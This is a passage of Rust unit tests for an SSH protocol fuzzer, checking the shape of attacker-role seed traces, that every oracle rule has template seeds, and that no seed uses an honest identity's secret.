        assert_eq!(io_counts(&seed_client_attacker_rekey(server)), (9, 7));
        assert_eq!(
            io_counts(&seed_client_attacker_channel_data(server)),
            (12, 7)
        );
    }

    // The server-attacker seed (attacker plays the server; the PUT is the CLIENT,
    // so this fuzzes the client-side parsers) builds and carries the full server
    // flight: banner + kexinit + kexdh-reply + newkeys + svc-accept + auth-success
    // = 6 inputs, each answered by the client (7 outputs with its opening flight),
    // on a single CLIENT agent.
    #[test]
    fn server_attacker_seed_shape() {
        let client = AgentName::first();
        let trace = seed_server_attacker_full_aesgcm(client);
        assert_eq!(io_counts(&trace), (6, 7), "server-attacker shape");
        assert_eq!(
            trace.descriptors.len(),
            1,
            "server-attacker descriptor count"
        );
        assert_eq!(
            trace.descriptors[0].protocol_config.typ,
            AgentType::Client,
            "server-attacker PUT must be the CLIENT role"
        );
    }

    /// Every oracle rule has template seeds, all of the corpora: no rule is
    /// dead for lack of a seed.
    #[test]
    fn every_rule_has_template_seeds() {
        let names: Vec<&str> = build_corpus()
            .into_iter()
            .chain(divergent_seeds())
            .map(|(_, n)| n)
            .collect();
        for rule in crate::wire_oracle::RULES {
            let seeds = TEMPLATES
                .iter()
                .find(|(r, _)| r == rule)
                .map(|(_, s)| *s)
                .unwrap_or(&[]);
            assert!(!seeds.is_empty(), "{rule} has no template seed");
            for seed in seeds {
                assert!(
                    names.contains(seed),
                    "{rule}: {seed} is no seed of the corpora"
                );
            }
        }
        assert_eq!(
            TEMPLATES.len(),
            crate::wire_oracle::RULES.len(),
            "a template for a rule that is no rule"
        );
    }

    /// No seed of the corpora uses an honest identity's secret: every symbol it uses is one of the
    /// signature's. The server-attacker seeds present the attacker's host keys, the
    /// client-attacker seeds log in as the attacker's accounts.
    #[test]
    fn no_seed_uses_an_honest_secret() {
        use crate::ssh::identities::{full_name, symbols_of, HONEST_SECRETS};
        use crate::ssh::SSH_SIGNATURE;
        for (trace, name) in build_corpus().into_iter().chain(divergent_seeds()) {
            for symbol in symbols_of(&trace) {
                assert!(!HONEST_SECRETS.contains(&symbol), "{name} uses {symbol}");
                assert!(
                    full_name(&SSH_SIGNATURE, symbol).is_some(),
                    "{name}: {symbol} is no symbol"
                );
            }
        }
    }
}
